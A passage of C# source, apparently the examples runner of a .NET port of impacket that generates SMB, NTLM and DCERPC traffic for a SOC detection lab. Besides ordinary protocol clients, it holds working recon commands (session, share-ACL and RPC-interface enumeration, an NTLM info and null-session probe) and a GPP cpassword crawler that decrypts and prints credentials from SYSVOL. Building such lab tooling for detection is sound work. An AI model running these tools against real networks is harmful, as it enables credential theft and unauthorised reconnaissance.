using DotNetPacket.Core;
using DotNetPacket.Protocols.Dcerpc;
using DotNetPacket.Protocols.Dcom;
using DotNetPacket.Protocols.Gpp;
using DotNetPacket.Protocols.Krb5;
using DotNetPacket.Protocols.Laps;
using DotNetPacket.Protocols.Ldap;
using DotNetPacket.Protocols.Ntlm;
using DotNetPacket.Protocols.Http;
using DotNetPacket.Protocols.Smb;
using DotNetPacket.Protocols.Tds;
using DotNetPacket.Examples;

// DotNetPacket examples runner — the lab harness, mirroring impacket's examples/ dir.
//
// Each example is a named command that builds and/or parses protocol structures
// so their wire bytes can be observed and diffed against stock impacket in the
// SOC lab. As protocol clients are ported, add their commands here (or, as they
// grow, as a class per example). Keep output observable: hex dumps, verbose logs.

// Strip and apply impacket-style global options (-hashes, -no-pass, -proxy) from anywhere on the
// command line, leaving each command's positional arguments intact.
args = GlobalOptions.Apply(args);

if (args.Length == 0)
{
    PrintUsage();
    return 0;
}

switch (args[0])
{
    case "smb-header":
    {
        // Build a sample SMB_COM_NEGOTIATE header and show its 32 wire bytes.
        var header = new SmbHeader
        {
            Command = 0x72, // SMB_COM_NEGOTIATE
            Flags = 0x18,
            Flags2 = 0xC853,
            Mid = 1,
        };
        Console.WriteLine("SMBv1 header (impacket smb.SMB.SMBHeader):");
        Console.Write(Hex.Dump(header.Pack()));
        return 0;
    }

    case "ntlm-negotiate":
    {
        // Build a sample NTLMSSP NEGOTIATE message and show its wire bytes.
        var message = new NtlmNegotiate
        {
            NegotiateFlags = 0xE2088297,
            DomainName = string.Empty,
            Workstation = string.Empty,
        };
        Console.WriteLine("NTLMSSP NEGOTIATE (impacket ntlm.NTLMAuthNegotiate):");
        Console.Write(Hex.Dump(message.Pack()));
        return 0;
    }

    case "smb2-negotiate":
    {
        // Live SMB2 NEGOTIATE against a lab host, mirroring a modern Windows client.
        if (args.Length < 2)
        {
            Console.Error.WriteLine("usage: smb2-negotiate <host> [port]");
            return 2;
        }

        string host = args[1];
        int port = args.Length >= 3 ? int.Parse(args[2]) : 445;

        using var client = new Smb2Client();
        client.Connect(host, port);
        Smb2NegotiateResult result = client.Negotiate();
        Smb2NegotiateResponse response = result.Response;

        Console.WriteLine($"Connected to {host}:{port}");
        Console.WriteLine($"  Dialect:      0x{(ushort)response.DialectRevision:x4} ({response.DialectRevision})");
        Console.WriteLine($"  ServerGuid:   {Hex.ToHexString(response.ServerGuid)}");
        Console.WriteLine($"  SecurityMode: {response.SecurityMode}");
        Console.WriteLine($"  Capabilities: {response.Capabilities}");
        Console.WriteLine($"  SecBuffer:    {response.SecurityBufferLength} bytes (SPNEGO/GSS token)");
        Console.WriteLine();
        // The negotiate contexts we advertised — a modern Windows client sends all five;
        // impacket sends only Preauth + Encryption (see docs/WIRE_DIFF.md).
        Smb2NegotiateRequest req = result.Request;
        Console.WriteLine("Advertised negotiate contexts (client -> server):");
        Console.WriteLine($"  Preauth integrity: SHA-512, {req.PreauthSalt.Length}-byte salt");
        Console.WriteLine($"  Encryption:        {string.Join(", ", req.Ciphers.Select(Smb2Cipher.Describe))}");
        Console.WriteLine($"  Compression:       {string.Join(", ", req.CompressionAlgorithms.Select(Smb2CompressionAlgorithm.Describe))}" +
            $" (flags {req.CompressionFlags})");
        Console.WriteLine($"  Netname:           {(string.IsNullOrEmpty(req.ServerName) ? "(none)" : req.ServerName)}");
        Console.WriteLine($"  Signing:           {string.Join(", ", req.SigningAlgorithms.Select(Smb2SigningAlgorithm.Describe))}");
        Console.WriteLine();
        Console.WriteLine($"--> NEGOTIATE request ({result.RequestBytes.Length} bytes):");
        Console.Write(Hex.Dump(result.RequestBytes));
        Console.WriteLine($"<-- NEGOTIATE response ({result.ResponseBytes.Length} bytes):");
        Console.Write(Hex.Dump(result.ResponseBytes));
        return 0;
    }

    case "smb2-login":
    {
        // Live SMB2 NEGOTIATE + NTLMv2 SESSION_SETUP against a lab host.
        Creds sc = Creds.ResolveOrExit(args, 1, "usage: smb2-login <[domain/]user[:password]@host> [port]");
        string host = sc.Host;
        string domain = sc.DomainOrEmpty;
        int port = args.Length > sc.NextIndex ? int.Parse(args[sc.NextIndex]) : 445;

        using var client = new Smb2Client();
        client.Connect(host, port);
        Smb2NegotiateResult negotiate = client.Negotiate();
        Smb2LoginResult login = client.Login(domain, sc.User, sc.PasswordOrEmpty);

        Console.WriteLine($"Connected to {host}:{port}");
        Console.WriteLine($"  Dialect:   0x{(ushort)negotiate.Response.DialectRevision:x4} ({negotiate.Response.DialectRevision})");
        Console.WriteLine($"  SessionId: 0x{login.SessionId:x16}");
        Console.WriteLine($"  Round 1:   {NtStatus.Describe(login.Round1Status)}");
        Console.WriteLine($"  Round 2:   {NtStatus.Describe(login.Round2Status)}");
        Console.WriteLine($"  Result:    {(login.Authenticated ? "AUTHENTICATED" : "FAILED")}");
        Console.WriteLine($"  Cipher:    {Smb2Cipher.Describe(client.NegotiatedCipher)}" +
            (client.Encrypting ? " (session encrypted)" : string.Empty));
        Console.WriteLine();
        Console.WriteLine($"--> SESSION_SETUP #1 ({login.Round1Request.Length} bytes):");
        Console.Write(Hex.Dump(login.Round1Request));
        Console.WriteLine($"<-- SESSION_SETUP #1 response ({login.Round1Response.Length} bytes):");
        Console.Write(Hex.Dump(login.Round1Response));
        Console.WriteLine($"--> SESSION_SETUP #2 ({login.Round2Request.Length} bytes):");
        Console.Write(Hex.Dump(login.Round2Request));
        Console.WriteLine($"<-- SESSION_SETUP #2 response ({login.Round2Response.Length} bytes):");
        Console.Write(Hex.Dump(login.Round2Response));
        return login.Authenticated ? 0 : 1;
    }

    case "smb2-connect":
    {
        // Live NEGOTIATE + NTLMv2 SESSION_SETUP + signed TREE_CONNECT to a share.
        const string ccUsage = "usage: smb2-connect <[domain/]user[:password]@host> <share> [port]";
        Creds _c = Creds.ResolveOrExit(args, 1, ccUsage);
        string host = _c.Host, user = _c.User, password = _c.PasswordOrEmpty, domain = _c.DomainOrEmpty;
        int ci = _c.NextIndex;
        if (ci >= args.Length)
        {
            Console.Error.WriteLine(ccUsage);
            return 2;
        }

        string share = args[ci++];
        int port = args.Length > ci ? int.Parse(args[ci]) : 445;

        using var client = new Smb2Client();
        client.Connect(host, port);
        Smb2NegotiateResult negotiate = client.Negotiate();
        Smb2LoginResult login = client.Login(domain, user, password);
        if (!login.Authenticated)
        {
            Console.Error.WriteLine($"Login failed: {NtStatus.Describe(login.Round2Status)}");
            return 1;
        }

        string uncPath = $@"\\{host}\{share}";
        Smb2TreeConnectResult tree = client.TreeConnect(uncPath);

        Console.WriteLine($"Connected to {host}:{port}");
        Console.WriteLine($"  Dialect:       0x{(ushort)negotiate.Response.DialectRevision:x4}");
        Console.WriteLine($"  Authenticated: yes (signing={(login.Signed ? "on" : "off")})");
        Console.WriteLine($"  TREE_CONNECT:  {NtStatus.Describe(tree.Status)} -> {uncPath}");
        if (tree.Connected)
        {
            Console.WriteLine($"  TreeId:        0x{tree.TreeId:x8}");
            Console.WriteLine($"  ShareType:     {tree.Response.ShareType}");
            Console.WriteLine($"  ShareFlags:    {tree.Response.ShareFlags}");
            Console.WriteLine($"  MaximalAccess: 0x{tree.Response.MaximalAccess:x8}");
            Console.WriteLine($"  ServerSig OK:  {tree.ServerSignatureValid}");
            uint disconnect = client.TreeDisconnect(tree.TreeId);
            Console.WriteLine($"  TREE_DISCONNECT: {NtStatus.Describe(disconnect)}");
        }

        return tree.Connected ? 0 : 1;
    }

    case "smb2-cat":
    {
        // Full file read: NEGOTIATE + SESSION_SETUP + TREE_CONNECT + CREATE + READ + CLOSE.
        const string catUsage = "usage: smb2-cat <[domain/]user[:password]@host> <share> <path> [port]";
        Creds _c = Creds.ResolveOrExit(args, 1, catUsage);
        string host = _c.Host, user = _c.User, password = _c.PasswordOrEmpty, domain = _c.DomainOrEmpty;
        int ci = _c.NextIndex;
        if (ci + 1 >= args.Length)
        {
            Console.Error.WriteLine(catUsage);
            return 2;
        }

        string share = args[ci++];
        string path = args[ci++];
        int port = args.Length > ci ? int.Parse(args[ci]) : 445;

        using var client = new Smb2Client();
        client.Connect(host, port);
        client.Negotiate();
        Smb2LoginResult login = client.Login(domain, user, password);
        if (!login.Authenticated)
        {
            Console.Error.WriteLine($"Login failed: {NtStatus.Describe(login.Round2Status)}");
            return 1;
        }

        Smb2TreeConnectResult tree = client.TreeConnect($@"\\{host}\{share}");
        if (!tree.Connected)
        {
            Console.Error.WriteLine($"Tree connect failed: {NtStatus.Describe(tree.Status)}");
            return 1;
        }

        byte[] content = client.ReadFile(tree.TreeId, path, out Smb2CreateResult open);
        client.TreeDisconnect(tree.TreeId);

        // A real client sends MxAc + QFid create contexts on the open; show what the server returned.
        if (open.Response.MaximalAccess is uint mxac)
        {
            Console.WriteLine($"MaximalAccess (MxAc context): 0x{mxac:x8}");
        }

        if (open.Response.OnDiskFileId is { } odid)
        {
            Console.WriteLine($"On-disk FileId (QFid context): {Hex.ToHexString(odid)}");
        }

        if (open.Response.GrantedLeaseState is { } lease)
        {
            Console.WriteLine($"Granted lease (RqLs context): {lease}");
        }

        Console.WriteLine($@"Read \\{host}\{share}\{path} ({content.Length} bytes, signing={(login.Signed ? "on" : "off")}):");
        Console.WriteLine("--------");
        Console.Out.Write(System.Text.Encoding.UTF8.GetString(content));
        Console.WriteLine("--------");
        return 0;
    }

    case "smb2-put":
    case "smb2-mkdir":
    case "smb2-rmdir":
    case "smb2-rm":
    case "smb2-mv":
    {
        // The smbclient.py write path over SMB2: put (upload), mkdir, rmdir, rm (delete file),
        // mv (rename). Plain SMB2 CREATE/WRITE/SET_INFO/CLOSE — faithful (the realistic divergences
        // ride in NEGOTIATE/SESSION_SETUP/CREATE contexts already). Lab write ops against a share.
        string verb = args[0];
        string usage = verb switch
        {
            "smb2-put" => "usage: smb2-put <[domain/]user[:password]@host> <share> <local-path> <remote-path> [port]",
            "smb2-mv" => "usage: smb2-mv <[domain/]user[:password]@host> <share> <old-path> <new-path> [port]",
            _ => $"usage: {verb} <[domain/]user[:password]@host> <share> <path> [port]",
        };
        Creds _c = Creds.ResolveOrExit(args, 1, usage);
        string host = _c.Host, user = _c.User, password = _c.PasswordOrEmpty, domain = _c.DomainOrEmpty;
        int ci = _c.NextIndex;
        bool twoPathVerb = verb is "smb2-put" or "smb2-mv";
        int needed = twoPathVerb ? 3 : 2; // share + (2 paths | 1 path)
        if (ci + needed > args.Length)
        {
            Console.Error.WriteLine(usage);
            return 2;
        }

        string share = args[ci++];
        string pathA = args[ci++];
        string pathB = twoPathVerb ? args[ci++] : string.Empty;
        int port = args.Length > ci ? int.Parse(args[ci]) : 445;

        using var client = new Smb2Client();
        client.Connect(host, port);
        client.Negotiate();
        Smb2LoginResult login = client.Login(domain, user, password);
        if (!login.Authenticated)
        {
            Console.Error.WriteLine($"Login failed: {NtStatus.Describe(login.Round2Status)}");
            return 1;
        }

        Smb2TreeConnectResult tree = client.TreeConnect($@"\\{host}\{share}");
        if (!tree.Connected)
        {
            Console.Error.WriteLine($"Tree connect failed: {NtStatus.Describe(tree.Status)}");
            return 1;
        }

        try
        {
            uint status;
            string what;
            switch (verb)
            {
                case "smb2-put":
                {
                    if (!File.Exists(pathA))
                    {
                        Console.Error.WriteLine($"Local file not found: {pathA}");
                        return 2;
                    }

                    byte[] data = File.ReadAllBytes(pathA);
                    status = client.WriteFile(tree.TreeId, pathB, data);
                    what = $@"put {pathA} -> \\{host}\{share}\{pathB} ({data.Length} bytes)";
                    break;
                }

                case "smb2-mkdir":
                    status = client.MakeDirectory(tree.TreeId, pathA);
                    what = $@"mkdir \\{host}\{share}\{pathA}";
                    break;
                case "smb2-rmdir":
                    status = client.RemoveDirectory(tree.TreeId, pathA);
                    what = $@"rmdir \\{host}\{share}\{pathA}";
                    break;
                case "smb2-rm":
                    status = client.DeleteFile(tree.TreeId, pathA);
                    what = $@"rm \\{host}\{share}\{pathA}";
                    break;
                default: // smb2-mv
                    status = client.Rename(tree.TreeId, pathA, pathB);
                    what = $@"mv \\{host}\{share}\{pathA} -> {pathB}";
                    break;
            }

            if (status == NtStatus.Success)
            {
                Console.WriteLine($"OK: {what} (signing={(login.Signed ? "on" : "off")}).");
                return 0;
            }

            Console.Error.WriteLine($"Failed: {what}: {NtStatus.Describe(status)}");
            return 1;
        }
        finally
        {
            client.TreeDisconnect(tree.TreeId);
        }
    }

    case "dcerpc-bind":
    {
        // NEGOTIATE + SESSION_SETUP + TREE_CONNECT(IPC$) + open pipe + DCERPC BIND.
        Creds _c = Creds.ResolveOrExit(args, 1, "usage: dcerpc-bind <[domain/]user[:password]@host> [interface] [port]\n  interface: srvsvc (default) | wkssvc | lsarpc | samr | svcctl");
        string host = _c.Host, user = _c.User, password = _c.PasswordOrEmpty, domain = _c.DomainOrEmpty;
        int ci = _c.NextIndex;
        string interfaceName = args.Length > ci ? args[ci++] : "srvsvc";
        int port = args.Length > ci ? int.Parse(args[ci]) : 445;

        DcerpcInterface? iface = DcerpcInterface.ByName(interfaceName);
        if (iface is null)
        {
            Console.Error.WriteLine($"Unknown interface '{interfaceName}'.");
            return 2;
        }

        using var client = new Smb2Client();
        client.Connect(host, port);
        client.Negotiate();
        Smb2LoginResult login = client.Login(domain, user, password);
        if (!login.Authenticated)
        {
            Console.Error.WriteLine($"Login failed: {NtStatus.Describe(login.Round2Status)}");
            return 1;
        }

        Smb2TreeConnectResult ipc = client.TreeConnect($@"\\{host}\IPC$");
        if (!ipc.Connected)
        {
            Console.Error.WriteLine($"IPC$ connect failed: {NtStatus.Describe(ipc.Status)}");
            return 1;
        }

        DcerpcPipe pipe = DcerpcPipe.Open(client, ipc.TreeId, iface.Pipe);
        DcerpcBindAck ack = pipe.Bind(iface);
        pipe.Close();
        client.TreeDisconnect(ipc.TreeId);

        Console.WriteLine($"Connected to {host}:{port}, IPC$ (signing={(login.Signed ? "on" : "off")})");
        Console.WriteLine($"  Pipe:         \\PIPE\\{iface.Pipe}");
        Console.WriteLine($"  Interface:    {iface.Name} {iface.Uuid} v{iface.VersionMajor}.{iface.VersionMinor}");
        Console.WriteLine($"  BIND reply:   {ack.PduType}");
        Console.WriteLine($"  Result:       {ack.Result} (reason {ack.Reason})");
        Console.WriteLine($"  SecondaryAddr: {ack.SecondaryAddress}");
        Console.WriteLine($"  Bound:        {(ack.Accepted ? "YES" : "NO")}");
        return ack.Accepted ? 0 : 1;
    }

    case "rpc-shares":
    {
        // Remote share enumeration via srvsvc NetrShareEnum (DCERPC over IPC$).
        Creds _c = Creds.ResolveOrExit(args, 1, $"usage: {args[0]} <[domain/]user[:password]@host> [port]");
        string host = _c.Host;
        string user = _c.User;
        string password = _c.PasswordOrEmpty;
        string domain = _c.DomainOrEmpty;
        int port = args.Length > _c.NextIndex ? int.Parse(args[_c.NextIndex]) : 445;

        using var client = new Smb2Client();
        client.Connect(host, port);
        client.Negotiate();
        Smb2LoginResult login = client.Login(domain, user, password);
        if (!login.Authenticated)
        {
            Console.Error.WriteLine($"Login failed: {NtStatus.Describe(login.Round2Status)}");
            return 1;
        }

        Smb2TreeConnectResult ipc = client.TreeConnect($@"\\{host}\IPC$");
        DcerpcPipe pipe = DcerpcPipe.Open(client, ipc.TreeId, DcerpcInterface.Srvsvc.Pipe);
        pipe.Bind(DcerpcInterface.Srvsvc);
        IReadOnlyList<ShareInfo1> shares = Srvsvc.NetrShareEnum(pipe);
        pipe.Close();
        client.TreeDisconnect(ipc.TreeId);

        Console.WriteLine($"Shares on {host} (via srvsvc NetrShareEnum, {shares.Count}):");
        Console.WriteLine($"  {"NAME",-16} {"TYPE",-10} REMARK");
        foreach (ShareInfo1 share in shares)
        {
            string type = share.Type + (share.IsSpecial ? "*" : string.Empty);
            Console.WriteLine($"  {share.Name,-16} {type,-10} {share.Remark}");
        }

        return 0;
    }

    case "rpc-shares2":
    {
        // Remote share enumeration via srvsvc NetrShareEnum level 2 — adds each share's local
        // filesystem path, permissions, and current/max connection counts.
        Creds _c = Creds.ResolveOrExit(args, 1, $"usage: {args[0]} <[domain/]user[:password]@host> [port]");
        string host = _c.Host, user = _c.User, password = _c.PasswordOrEmpty, domain = _c.DomainOrEmpty;
        int port = args.Length > _c.NextIndex ? int.Parse(args[_c.NextIndex]) : 445;

        using var client = new Smb2Client();
        client.Connect(host, port);
        client.Negotiate();
        Smb2LoginResult login = client.Login(domain, user, password);
        if (!login.Authenticated)
        {
            Console.Error.WriteLine($"Login failed: {NtStatus.Describe(login.Round2Status)}");
            return 1;
        }

        Smb2TreeConnectResult ipc = client.TreeConnect($@"\\{host}\IPC$");
        DcerpcPipe pipe = DcerpcPipe.Open(client, ipc.TreeId, DcerpcInterface.Srvsvc.Pipe);
        pipe.Bind(DcerpcInterface.Srvsvc);
        IReadOnlyList<ShareInfo2> shares = Srvsvc.NetrShareEnum2(pipe);
        pipe.Close();
        client.TreeDisconnect(ipc.TreeId);

        Console.WriteLine($"Shares on {host} (via srvsvc NetrShareEnum level 2, {shares.Count}):");
        Console.WriteLine($"  {"NAME",-16} {"TYPE",-10} {"USES",-8} {"PATH",-32} REMARK");
        foreach (ShareInfo2 share in shares)
        {
            string type = share.Type + (share.IsSpecial ? "*" : string.Empty);
            string uses = $"{share.CurrentUses}/{(share.MaxUses == 0xFFFFFFFF ? "∞" : share.MaxUses.ToString())}";
            Console.WriteLine($"  {share.Name,-16} {type,-10} {uses,-8} {share.Path,-32} {share.Remark}");
        }

        return 0;
    }

    case "rpc-shares502":
    {
        // Remote share enumeration via srvsvc NetrShareEnum level 502 — adds each share's
        // self-relative security descriptor (the share-level ACL that governs who may connect).
        Creds _c = Creds.ResolveOrExit(args, 1, $"usage: {args[0]} <[domain/]user[:password]@host> [port]");
        string host = _c.Host, user = _c.User, password = _c.PasswordOrEmpty, domain = _c.DomainOrEmpty;
        int port = args.Length > _c.NextIndex ? int.Parse(args[_c.NextIndex]) : 445;

        using var client = new Smb2Client();
        client.Connect(host, port);
        client.Negotiate();
        Smb2LoginResult login = client.Login(domain, user, password);
        if (!login.Authenticated)
        {
            Console.Error.WriteLine($"Login failed: {NtStatus.Describe(login.Round2Status)}");
            return 1;
        }

        Smb2TreeConnectResult ipc = client.TreeConnect($@"\\{host}\IPC$");
        DcerpcPipe pipe = DcerpcPipe.Open(client, ipc.TreeId, DcerpcInterface.Srvsvc.Pipe);
        pipe.Bind(DcerpcInterface.Srvsvc);
        IReadOnlyList<ShareInfo502> shares = Srvsvc.NetrShareEnum502(pipe);
        pipe.Close();
        client.TreeDisconnect(ipc.TreeId);

        Console.WriteLine($"Shares on {host} (via srvsvc NetrShareEnum level 502, {shares.Count}):");
        Console.WriteLine($"  {"NAME",-16} {"TYPE",-10} {"PATH",-32} SECURITY DESCRIPTOR");
        foreach (ShareInfo502 share in shares)
        {
            string type = share.Type + (share.IsSpecial ? "*" : string.Empty);
            string sd = share.SecurityDescriptor.Length == 0
                ? "(none)"
                : $"{share.SecurityDescriptor.Length}B, control 0x{share.Control:x4}, " +
                  (share.HasDacl ? $"DACL {share.DaclAceCount} ACE(s)" : "no DACL");
            Console.WriteLine($"  {share.Name,-16} {type,-10} {share.Path,-32} {sd}");
        }

        return 0;
    }

    case "rpc-sessions":
    case "netview":
    {
        // Enumerate the SMB sessions established to the server via srvsvc NetrSessionEnum (level 10) —
        // the "who is connected to this host" recon that net session / netview perform.
        Creds _c = Creds.ResolveOrExit(args, 1, $"usage: {args[0]} <[domain/]user[:password]@host> [port]");
        string host = _c.Host;
        string user = _c.User;
        string password = _c.PasswordOrEmpty;
        string domain = _c.DomainOrEmpty;
        int port = args.Length > _c.NextIndex ? int.Parse(args[_c.NextIndex]) : 445;

        using var client = new Smb2Client();
        client.Connect(host, port);
        client.Negotiate();
        Smb2LoginResult login = client.Login(domain, user, password);
        if (!login.Authenticated)
        {
            Console.Error.WriteLine($"Login failed: {NtStatus.Describe(login.Round2Status)}");
            return 1;
        }

        Smb2TreeConnectResult ipc = client.TreeConnect($@"\\{host}\IPC$");
        DcerpcPipe pipe = DcerpcPipe.Open(client, ipc.TreeId, DcerpcInterface.Srvsvc.Pipe);
        pipe.Bind(DcerpcInterface.Srvsvc);
        IReadOnlyList<SessionInfo1> sessions = Srvsvc.NetrSessionEnum(pipe);
        pipe.Close();
        client.TreeDisconnect(ipc.TreeId);

        Console.WriteLine($"Sessions on {host} (via srvsvc NetrSessionEnum level 1, {sessions.Count}):");
        Console.WriteLine($"  {"CLIENT",-24} {"USER",-24} {"OPENS",6} {"ACTIVE",8} {"IDLE",8}");
        foreach (SessionInfo1 s in sessions)
        {
            Console.WriteLine($"  {s.ClientName,-24} {s.UserName,-24} {s.NumOpens,6} {s.SecondsActive,7}s {s.SecondsIdle,7}s");
        }

        return 0;
    }

    case "rpc-shares-sealed":
    {
        // Same srvsvc NetrShareEnum, but over an NTLMSSP-authenticated bind with
        // per-PDU packet privacy (seal) or integrity (sign) — the sign/seal RPC a
        // modern Windows client speaks. Lets the SOC capture signed/sealed DCERPC.
        Creds _c = Creds.ResolveOrExit(args, 1, "usage: rpc-shares-sealed <[domain/]user[:password]@host> [seal|sign] [port]");
        string host = _c.Host, user = _c.User, password = _c.PasswordOrEmpty, domain = _c.DomainOrEmpty;
        int ci = _c.NextIndex;
        DcerpcAuthLevel level = args.Length > ci && args[ci].Equals("sign", StringComparison.OrdinalIgnoreCase)
            ? DcerpcAuthLevel.PacketIntegrity
            : DcerpcAuthLevel.PacketPrivacy;
        if (args.Length > ci && (args[ci].Equals("sign", StringComparison.OrdinalIgnoreCase) || args[ci].Equals("seal", StringComparison.OrdinalIgnoreCase)))
        {
            ci++;
        }

        int port = args.Length > ci ? int.Parse(args[ci]) : 445;

        using var client = new Smb2Client();
        client.Connect(host, port);
        client.Negotiate();
        Smb2LoginResult login = client.Login(domain, user, password);
        if (!login.Authenticated)
        {
            Console.Error.WriteLine($"Login failed: {NtStatus.Describe(login.Round2Status)}");
            return 1;
        }

        Smb2TreeConnectResult ipc = client.TreeConnect($@"\\{host}\IPC$");
        DcerpcPipe pipe = DcerpcPipe.Open(client, ipc.TreeId, DcerpcInterface.Srvsvc.Pipe);
        DcerpcBindAck ack = pipe.BindAuthenticated(DcerpcInterface.Srvsvc, domain, user, password, level);
        if (!ack.Accepted)
        {
            Console.Error.WriteLine($"Authenticated bind rejected: {ack.RejectionDescription}");
            return 1;
        }

        IReadOnlyList<ShareInfo1> shares = Srvsvc.NetrShareEnum(pipe);
        pipe.Close();
        client.TreeDisconnect(ipc.TreeId);

        string levelName = level == DcerpcAuthLevel.PacketPrivacy ? "PKT_PRIVACY (seal)" : "PKT_INTEGRITY (sign)";
        Console.WriteLine($"Shares on {host} (srvsvc NetrShareEnum over NTLMSSP {levelName}, {shares.Count}):");
        Console.WriteLine($"  {"NAME",-16} {"TYPE",-10} REMARK");
        foreach (ShareInfo1 share in shares)
        {
            string type = share.Type + (share.IsSpecial ? "*" : string.Empty);
            Console.WriteLine($"  {share.Name,-16} {type,-10} {share.Remark}");
        }

        return 0;
    }

    case "rpc-dump":
    {
        // Enumerate the RPC interfaces registered on an endpoint via the mgmt
        // interface (rpc_mgmt_inq_if_ids) — the impacket rpcdump.py recon behavior.
        Creds _c = Creds.ResolveOrExit(args, 1, $"usage: {args[0]} <[domain/]user[:password]@host> [port]");
        string host = _c.Host;
        string user = _c.User;
        string password = _c.PasswordOrEmpty;
        string domain = _c.DomainOrEmpty;
        int port = args.Length > _c.NextIndex ? int.Parse(args[_c.NextIndex]) : 445;

        using var client = new Smb2Client();
        client.Connect(host, port);
        client.Negotiate();
        Smb2LoginResult login = client.Login(domain, user, password);
        if (!login.Authenticated)
        {
            Console.Error.WriteLine($"Login failed: {NtStatus.Describe(login.Round2Status)}");
            return 1;
        }

        Smb2TreeConnectResult ipc = client.TreeConnect($@"\\{host}\IPC$");
        DcerpcPipe pipe = DcerpcPipe.Open(client, ipc.TreeId, DcerpcInterface.Mgmt.Pipe);
        pipe.Bind(DcerpcInterface.Mgmt);
        IReadOnlyList<DcerpcInterfaceId> ifaces = Mgmt.InquireInterfaceIds(pipe);
        pipe.Close();
        client.TreeDisconnect(ipc.TreeId);

        Console.WriteLine($"RPC interfaces registered on {host} (via mgmt inq_if_ids, {ifaces.Count}):");
        foreach (DcerpcInterfaceId iface in ifaces)
        {
            Console.WriteLine($"  {iface}");
        }

        return 0;
    }

    case "gpp-passwords":
    {
        // Get-GPPPassword.py: recursively crawl an SMB share (default SYSVOL) for GPP XML
        // files, carve every cpassword, and decrypt it with Microsoft's published GPP key.
        // Finding a cpassword is a misconfiguration signal; the key is public (MS14-025, 2014).
        Creds _c = Creds.ResolveOrExit(args, 1, $"usage: {args[0]} <[domain/]user[:password]@host> [share=SYSVOL] [port]");
        string host = _c.Host;
        string user = _c.User;
        string password = _c.PasswordOrEmpty;
        string domain = _c.DomainOrEmpty;
        int gi = _c.NextIndex;
        string share = args.Length > gi ? args[gi++] : "SYSVOL";
        int port = args.Length > gi ? int.Parse(args[gi]) : 445;

        using var client = new Smb2Client();
        client.Connect(host, port);
        client.Negotiate();
        Smb2LoginResult login = client.Login(domain, user, password);
        if (!login.Authenticated)
        {
            Console.Error.WriteLine($"Login failed: {NtStatus.Describe(login.Round2Status)}");
            return 1;
        }

        Smb2TreeConnectResult tree = client.TreeConnect($@"\\{host}\{share}");
        if (!tree.Connected)
        {
            Console.Error.WriteLine($"TREE_CONNECT to {share} failed: {NtStatus.Describe(tree.Status)}");
            return 1;
        }

        Console.WriteLine($"Crawling \\\\{host}\\{share} for GPP cpasswords (Get-GPPPassword.py)...");
        int xmlCount = 0;
        int findingCount = 0;

        // Breadth-first walk of the share, like impacket, listing each directory for *.xml.
        var queue = new Queue<string>();
        queue.Enqueue(string.Empty); // share root
        var seen = new HashSet<string>();
        while (queue.Count > 0)
        {
            string dir = queue.Dequeue();
            if (!seen.Add(dir) || seen.Count > 20_000)
            {
                continue;
            }

            IReadOnlyList<Smb2DirectoryEntry> entries;
            try
            {
                entries = client.ListDirectory(tree.TreeId, dir);
            }
            catch (IOException)
            {
                continue; // unreadable subtree — skip, keep crawling (impacket does the same)
            }

            foreach (Smb2DirectoryEntry entry in entries)
            {
                if (entry.Name is "." or "..")
                {
                    continue;
                }

                string childPath = dir.Length == 0 ? entry.Name : $@"{dir}\{entry.Name}";
                if (entry.IsDirectory)
                {
                    queue.Enqueue(childPath);
                }
                else if (entry.Name.EndsWith(".xml", StringComparison.OrdinalIgnoreCase))
                {
                    xmlCount++;
                    byte[] raw;
                    try
                    {
                        raw = client.ReadFile(tree.TreeId, childPath);
                    }
                    catch (IOException)
                    {
                        continue;
                    }

                    string content = DecodeXml(raw);
                    if (!GppPreferences.ContainsCpassword(content))
                    {
                        continue;
                    }

                    foreach (GppFinding f in GppPreferences.Parse(childPath, content))
                    {
                        findingCount++;
                        Console.WriteLine();
                        Console.WriteLine($"[+] Found a {f.Type} GPP cpassword:");
                        Console.WriteLine($"    file     : \\\\{host}\\{share}\\{f.File}");
                        if (!string.IsNullOrEmpty(f.Name)) Console.WriteLine($"    name     : {f.Name}");
                        if (!string.IsNullOrEmpty(f.UserName)) Console.WriteLine($"    userName : {f.UserName}");
                        if (!string.IsNullOrEmpty(f.NewName)) Console.WriteLine($"    newName  : {f.NewName}");
                        if (!string.IsNullOrEmpty(f.RunAs)) Console.WriteLine($"    runAs    : {f.RunAs}");
                        Console.WriteLine($"    password : {f.Password}");
                        if (!string.IsNullOrEmpty(f.Changed)) Console.WriteLine($"    changed  : {f.Changed}");
                    }
                }
            }
        }

        client.TreeDisconnect(tree.TreeId);
        Console.WriteLine();
        Console.WriteLine($"Scanned {xmlCount} XML file(s); {findingCount} cpassword finding(s).");
        return 0;
    }

    case "smb-ntlminfo":
    {
        // DumpNTLMInfo.py: dump remote host info from the NTLM handshake, no credentials.
        // SMB2 NEGOTIATE (dialect, signing, I/O sizes, times) + an anonymous SESSION_SETUP
        // whose NTLM CHALLENGE discloses host/domain/DNS names and OS build; then a
        // blank-credential AUTHENTICATE to test for a null session. Also probes SMBv1.
        if (args.Length < 2)
        {
            Console.Error.WriteLine("usage: smb-ntlminfo <host> [port]");
            return 2;
        }

        string host = args[1];
        int port = args.Length >= 3 ? int.Parse(args[2]) : 445;

        bool smb1 = Smb1NegotiateProbe.IsEnabled(host, port);

        using var client = new Smb2Client();
        client.Connect(host, port);
        Smb2NegotiateResponse nego = client.Negotiate().Response;
        Smb2NtlmInfoResult info = client.ProbeNtlmInfo();
        NtlmChallenge challenge = info.Challenge;
        AvPairs av = AvPairs.Parse(challenge.TargetInfo);

        static string Utf16(byte[]? v) => v is null ? string.Empty : System.Text.Encoding.Unicode.GetString(v);
        static string FormatSize(uint bytes)
        {
            if (bytes == 0) return "0 B";
            string[] units = { "B", "KB", "MB", "GB", "TB" };
            double size = bytes;
            int i = 0;
            while (size >= 1024 && i < units.Length - 1) { size /= 1024; i++; }
            return $"{size:0.##} {units[i]}";
        }
        static string FileTime(ulong ft) =>
            ft == 0 ? "(not provided)" : DateTime.FromFileTimeUtc((long)ft).ToString("yyyy-MM-dd HH:mm:ss 'UTC'");

        string signing = (nego.SecurityMode & Smb2SecurityMode.SigningRequired) != 0
            ? "signing enabled | required"
            : (nego.SecurityMode & Smb2SecurityMode.SigningEnabled) != 0
                ? "signing enabled (not required)"
                : "signing off";

        Console.WriteLine($"NTLM info for {host}:{port} (DumpNTLMInfo.py, no credentials)");
        Console.WriteLine($"  SMBv1 enabled    : {smb1}");
        Console.WriteLine($"  Preferred dialect: 0x{(ushort)nego.DialectRevision:x4} ({nego.DialectRevision})");
        Console.WriteLine($"  Server security  : {signing}");
        Console.WriteLine($"  Max read size    : {FormatSize(nego.MaxReadSize)} ({nego.MaxReadSize} bytes)");
